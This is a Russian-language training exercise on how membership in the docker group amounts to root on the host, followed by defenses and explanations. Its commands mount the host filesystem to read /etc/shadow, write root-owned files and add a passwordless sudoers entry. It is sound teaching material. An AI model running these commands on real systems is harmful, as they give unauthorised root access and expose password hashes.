# Упражнение 1 — Docker Group = Root

> 🔴 **Только учебная VM / WSL2, которую не жалко.** Здесь вы реально становитесь
> root на хосте. На рабочей машине не выполняйте.

## Цель

Убедиться на своих руках: членство в группе `docker` — это **root-эквивалент**.
Не «почти root», не «root в контейнере» — именно root на самом хосте.

## Предусловия

```bash
whoami        # НЕ root (обычный пользователь)
id            # смотрим uid — не 0
groups        # в списке должно быть: docker
```

Если группы `docker` нет — атака как раз и невозможна. В этом весь смысл защиты.

---

## Задание 1. Прочитать секреты хоста (5 мин)

Смонтируйте корень хоста внутрь контейнера и «переедьте» в него через `chroot`:

```bash
docker run -it --rm -v /:/host alpine chroot /host sh
```

Внутри — это уже файловая система хоста с правами root:

```bash
cat /etc/shadow | head -5     # хэши паролей всех пользователей хоста
exit
```

**Вопрос:** вы не вводили ни `sudo`, ни пароль root. Почему `/etc/shadow` открылся?

---

## Задание 2. Записать на хост (3 мин)

Контейнер по умолчанию — root, а `user` namespace общий с хостом, поэтому запись
идёт от настоящего root:

```bash
docker run --rm -v /tmp:/tmp alpine sh -c "echo 'HACKED by container' > /tmp/pwned.txt"
cat /tmp/pwned.txt
ls -la /tmp/pwned.txt          # владелец — root:root, хотя вы не root
```

**Вопрос:** кто владелец файла и почему именно он?

---

## Задание 3 (продвинутое). Полный захват хоста

Выдать себе root без пароля через `sudoers.d`:

```bash
docker run --rm -v /etc/sudoers.d:/etc/sudoers.d alpine sh -c \
  "echo '$(whoami) ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/pwned"

sudo -n whoami                 # root — без ввода пароля
```

**Обязательно уберите за собой:**

```bash
sudo rm -f /etc/sudoers.d/pwned /tmp/pwned.txt
```

---

## Защита

Проверьте, кто у вас в группе `docker` — это список тех, у кого фактически root:

```bash
getent group docker
```

Меры (по возрастанию надёжности):

1. **Не выдавать группу `docker`** «ради удобства». Документируйте её как привилегию,
   равную `sudo`-без-пароля.
2. **Rootless Docker** — демон работает от обычного пользователя, а не от root:
   <https://docs.docker.com/engine/security/rootless/>
3. **Podman** — демонлесс + rootless по умолчанию, drop-in замена CLI.
4. **userns-remap** (`/etc/docker/daemon.json`) — root контейнера маппится в
   непривилегированный UID хоста. Ослабляет большинство векторов этого воркшопа:

```json
{ "userns-remap": "default" }
```

```bash
sudo systemctl restart docker
```

После рестарта повторите Задание 2: файл в `/tmp` будет принадлежать не `root`,
а remapped-UID (обычно **100000**) — то есть «никому» с точки зрения хоста.

---

## Разбор вопросов

- **Почему читаем `/etc/shadow`?** Docker daemon работает от root. Флаг `-v /:/host`
  отдаёт контейнеру корневую ФС хоста, а процесс в контейнере — это root (UID 0).
  `user` namespace по умолчанию общий → UID 0 контейнера = UID 0 хоста.
- **Кто владелец `pwned.txt`?** `root:root` — по той же причине: писал настоящий
  хостовый root.
- **Вывод:** доступ к Docker daemon = root на хосте. Группа `docker` раздаёт этот доступ.
